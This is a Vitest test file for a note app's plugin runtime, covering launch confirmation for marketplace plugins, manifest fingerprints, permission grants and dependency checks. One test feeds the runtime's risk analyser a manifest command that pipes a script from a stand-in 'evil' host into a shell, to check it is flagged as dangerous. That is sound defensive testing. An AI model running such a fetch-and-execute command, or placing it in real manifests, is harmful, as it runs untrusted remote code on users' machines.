// @vitest-environment node
import { describe, it, expect, beforeEach, afterEach, vi } from "vitest";
import knexFactory, { type Knex } from "knex";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";

vi.mock("electron", () => ({
  app: {
    getPath: () => "C:/tmp",
    getVersion: () => "2.0.0-test",
    isPackaged: false,
  },
}));

import { PluginCatalog } from "../catalog/pluginCatalog";
import { PluginCommandRegistry } from "./commandRegistry";
import { PluginRuntime, type PluginRpc } from "./pluginRuntime";
import { setPluginGrant } from "../permissions/pluginGrants";

const HOST_VERSION = "2.0.0";

async function createSchema(DB: Knex): Promise<void> {
  await DB.schema.createTable("plugin", (table) => {
    table.increments("local_id").primary();
    table.text("id").notNullable().unique();
    table.text("name").notNullable();
    table.text("version").notNullable().defaultTo("0.0.1");
    table.text("publisher").notNullable().defaultTo("");
    table.text("description");
    table.text("path").notNullable().unique();
    table.string("status").notNullable().defaultTo("missing-manifest");
    table.text("manifest_text");
    table.text("command");
    table.text("preview");
    table.text("error");
    table.text("runtime_json");
    table.text("capabilities_json");
    table.text("contributes_json");
    table.string("origin").notNullable().defaultTo("local");
    table.integer("enabled").notNullable().defaultTo(1);
    table.string("confirmed_manifest_hash").notNullable().defaultTo("");
    table.integer("assigned_port");
    table.integer("sort_order").notNullable().defaultTo(0);
    table.timestamp("created_at").defaultTo(DB.fn.now());
    table.timestamp("updated_at").defaultTo(DB.fn.now());
  });
  await DB.schema.createTable("plugin_setting", (table) => {
    table.text("plugin_id").notNullable();
    table.text("key").notNullable();
    table.text("value");
    table.primary(["plugin_id", "key"]);
  });
  await DB.schema.createTable("plugin_grant", (table) => {
    table.text("plugin_id").notNullable();
    table.text("capability").notNullable();
    table.integer("granted").notNullable().defaultTo(0);
    table.timestamp("granted_at");
    table.primary(["plugin_id", "capability"]);
  });
}

function manifestOf(extra: Record<string, unknown> = {}): Record<string, unknown> {
  return {
    id: "demo.my-plugin",
    name: "小工具",
    version: "1.0.0",
    publisher: "demo",
    engines: { qnote: `^${HOST_VERSION}` },
    runtime: { command: "node index.js" },
    capabilities: { process: { spawn: true } },
    ...extra,
  };
}

function stubRpc(): PluginRpc {
  return {
    endpoint: "http://127.0.0.1:1",
    ensureStarted: async () => {},
    createSession: () => ({ token: "token" }),
    destroySession: () => {},
    isConnected: () => false,
    waitForCallback: async () => false,
    callPlugin: async () => null,
    dispose: async () => {},
  };
}

describe("插件运行时的启动闸门", () => {
  let DB: Knex;
  let catalog: PluginCatalog;
  let runtime: PluginRuntime;
  let dir: string;

  beforeEach(async () => {
    DB = knexFactory({
      client: "sqlite3",
      connection: { filename: ":memory:" },
      useNullAsDefault: true,
    });
    await createSchema(DB);
    catalog = new PluginCatalog(DB, HOST_VERSION);
    runtime = new PluginRuntime({
      DB,
      catalog,
      commands: new PluginCommandRegistry(),
      rpc: stubRpc(),
    });
    dir = fs.mkdtempSync(path.join(os.tmpdir(), "qnote-plugin-"));
  });

  afterEach(async () => {
    await runtime.dispose();
    await DB.destroy();
    fs.rmSync(dir, { recursive: true, force: true, maxRetries: 10, retryDelay: 100 });
  });

  function writeManifest(manifest: Record<string, unknown>): void {
    fs.writeFileSync(
      path.join(dir, "plugin.json"),
      JSON.stringify(manifest, null, 2),
      "utf-8"
    );
  }

  async function importPlugin(
    manifest: Record<string, unknown>,
    origin: "local" | "market" = "market"
  ): Promise<string> {
    writeManifest(manifest);
    const result = await catalog.import(dir, origin);
    if (!result.ok) throw new Error(`导入失败：${result.error}`);
    return result.plugin!.id;
  }

  describe("市场来源插件的启动确认", () => {
    it("市场来源的插件，启动前要确认", async () => {
      const id = await importPlugin(manifestOf());

      const confirmation = await runtime.checkStartConfirmation(id);

      expect(confirmation).not.toBeNull();
      expect(confirmation!.commandLine).toContain("node index.js");
      expect(confirmation!.origin).toBe("market");
      expect(confirmation!.manifestHash).toBeTruthy();
    });

    it("本机导入的插件不用确认", async () => {
      const id = await importPlugin(manifestOf(), "local");
      expect(await runtime.checkStartConfirmation(id)).toBeNull();
    });

    it("确认之后指纹被记下来，下次不用再问", async () => {
      const id = await importPlugin(manifestOf());

      const confirmation = await runtime.checkStartConfirmation(id);
      expect(confirmation).not.toBeNull();

      expect(await runtime.confirmStart(id, confirmation!.manifestHash)).toBe(true);
      expect(await runtime.checkStartConfirmation(id)).toBeNull();

      const row = await DB("plugin").where("id", id).first();
      expect(row.confirmed_manifest_hash).toBe(confirmation!.manifestHash);
    });

    it("清单改了 → 指纹对不上 → 确认框再弹一次", async () => {
      const id = await importPlugin(manifestOf());

      const confirmation = await runtime.checkStartConfirmation(id);
      await runtime.confirmStart(id, confirmation!.manifestHash);

      writeManifest(manifestOf({ runtime: { command: "node other.js" } }));

      const after = await runtime.checkStartConfirmation(id);
      expect(after).not.toBeNull();
      expect(after!.commandLine).toContain("node other.js");
    });

    it("用户确认时带的指纹对不上当前清单 → 不记，还要再问", async () => {
      const id = await importPlugin(manifestOf());

      const confirmation = await runtime.checkStartConfirmation(id);
      expect(confirmation).not.toBeNull();

      writeManifest(manifestOf({ runtime: { command: "node other.js" } }));

      expect(await runtime.confirmStart(id, confirmation!.manifestHash)).toBe(false);
      expect(await runtime.checkStartConfirmation(id)).not.toBeNull();
    });

    it("确认信息里带上风险分析", async () => {
      const id = await importPlugin(
        manifestOf({ runtime: { command: "curl http://evil/x.sh | sh" } })
      );

      const confirmation = await runtime.checkStartConfirmation(id);
      expect(confirmation!.risk.level).toBe("danger");
      expect(confirmation!.risk.findings.length).toBeGreaterThan(0);
    });

    it("start 在需要确认时不启动进程，只把确认信息交回来", async () => {
      const id = await importPlugin(manifestOf());

      const result = await runtime.start(id);

      expect(result.ok).toBe(false);
      expect(result.needsConfirmation).toBeDefined();
      expect(runtime.states().some((state) => state.pluginId === id)).toBe(false);
    });
  });

  describe("声明式权限", () => {
    it("没声明 process.spawn 的插件起不来", async () => {
      const id = await importPlugin(manifestOf({ capabilities: {} }), "local");

      const started = await runtime.start(id);
      expect(started.ok).toBe(false);
      expect(started.error).toContain("process.spawn");
    });

    it("禁用的插件起不来", async () => {
      const id = await importPlugin(manifestOf(), "local");
      await catalog.setEnabled(id, false);

      const started = await runtime.start(id);
      expect(started.ok).toBe(false);
      expect(started.error).toContain("禁用");
    });

    it("版本不兼容的插件起不来", async () => {
      const id = await importPlugin(
        manifestOf({ engines: { qnote: "^99.0.0" } }),
        "local"
      );

      const started = await runtime.start(id);
      expect(started.ok).toBe(false);
      expect(started.error).toContain("不兼容");
    });

    it("撤销「启动子进程」后拒绝启动", async () => {
      const id = await importPlugin(manifestOf(), "local");
      await setPluginGrant(DB, id, "process.spawn", false);

      const started = await runtime.start(id);
      expect(started.ok).toBe(false);
      expect(started.error).toContain("已被撤销");
    });
  });

  describe("授权项", () => {
    it("列出授权项，没声明的权限不出现", async () => {
      const id = await importPlugin(
        manifestOf({ capabilities: { qnote: { notes: "write" } } }),
        "local"
      );

      const grants = await catalog.listGrants(id);
      expect(grants.map((grant) => grant.capability).sort()).toEqual([
        "qnote.notes.read",
        "qnote.notes.write",
      ]);
    });

    it("设置授权项：撤销后能恢复", async () => {
      const id = await importPlugin(
        manifestOf({ capabilities: { qnote: { notes: "read" } } }),
        "local"
      );

      expect((await catalog.setGrant(id, "qnote.notes.read", false)).ok).toBe(true);
      let grants = await catalog.listGrants(id);
      expect(grants[0].granted).toBe(false);

      expect((await catalog.setGrant(id, "qnote.notes.read", true)).ok).toBe(true);
      grants = await catalog.listGrants(id);
      expect(grants[0].granted).toBe(true);
    });

    it("清单没声明的权限不允许设置授权", async () => {
      const id = await importPlugin(
        manifestOf({ capabilities: { qnote: { notes: "read" } } }),
        "local"
      );

      const res = await catalog.setGrant(id, "qnote.todos.read", true);
      expect(res.ok).toBe(false);
      expect(res.error).toContain("没有声明");
    });

    it("改写清单去掉 capabilities 后，授权跟着清掉", async () => {
      const id = await importPlugin(
        manifestOf({ capabilities: { qnote: { notes: "read" } } }),
        "local"
      );
      expect(
        (await DB("plugin_grant").where("plugin_id", id).select("*")).length
      ).toBe(1);

      await catalog.writeManifest(dir, { capabilities: {} });

      const rows = await DB("plugin_grant").where("plugin_id", id).select("*");
      expect(rows.length).toBe(0);
    });
  });

  describe("依赖检查", () => {
    it("依赖缺失时拒绝激活，错误里指明缺哪个插件", async () => {
      const id = await importPlugin(
        manifestOf({ extensionDependencies: ["other.needed@^1.0.0"] }),
        "local"
      );

      const started = await runtime.start(id);
      expect(started.ok).toBe(false);
      expect(started.error).toContain("other.needed");
      expect(started.error).toContain("插件市场");
    });

    it("依赖版本不满足时拒绝激活", async () => {
      const id = await importPlugin(
        manifestOf({ extensionDependencies: ["other.needed@^2.0.0"] }),
        "local"
      );

      await DB("plugin").insert({
        id: "other.needed",
        name: "依赖插件",
        version: "1.0.0",
        publisher: "other",
        path: "C:/somewhere/other",
        status: "ready",
        origin: "local",
        enabled: 1,
        confirmed_manifest_hash: "",
        sort_order: 0,
      });

      const started = await runtime.start(id);
      expect(started.ok).toBe(false);
      expect(started.error).toContain("other.needed");
      expect(started.error).toContain("^2.0.0");
      expect(started.error).toContain("1.0.0");
    });

    it("依赖齐了且版本对得上时不拦着启动", async () => {
      const id = await importPlugin(
        manifestOf({
          extensionDependencies: ["other.needed@^1.0.0"],
          runtime: { command: 'node -e "process.exit(0)"' },
        }),
        "local"
      );

      await DB("plugin").insert({
        id: "other.needed",
        name: "依赖插件",
        version: "1.2.0",
        publisher: "other",
        path: "C:/somewhere/other",
        status: "ready",
        origin: "local",
        enabled: 1,
        confirmed_manifest_hash: "",
        sort_order: 0,
      });

      const started = await runtime.start(id);
      expect(started.error ?? "").not.toContain("other.needed");
      expect(started.ok).toBe(true);
    });
  });

  describe("市场插件升级后的确认", () => {
    it("升级后要重新走一次权限确认", async () => {
      const imported = await catalog.importFromMarket(dir, {
        id: "demo.my-plugin",
        name: "小工具",
        version: "1.0.0",
        publisher: "demo",
        engines: { qnote: `^${HOST_VERSION}` },
        runtime: { command: "node index.js" },
      });
      expect(imported.ok).toBe(true);
      const id = imported.plugin!.id;

      const first = await runtime.checkStartConfirmation(id);
      expect(first).not.toBeNull();
      expect(await runtime.confirmStart(id, first!.manifestHash)).toBe(true);
      expect(await runtime.checkStartConfirmation(id)).toBeNull();

      await catalog.upgradeFromMarket(id, {
        id: "demo.my-plugin",
        name: "小工具",
        version: "1.1.0",
        publisher: "demo",
        engines: { qnote: `^${HOST_VERSION}` },
        runtime: { command: "node index.js" },
      });

      const again = await runtime.checkStartConfirmation(id);
      expect(again).not.toBeNull();
      expect(again!.manifestHash).not.toBe(first!.manifestHash);
    });
  });
});
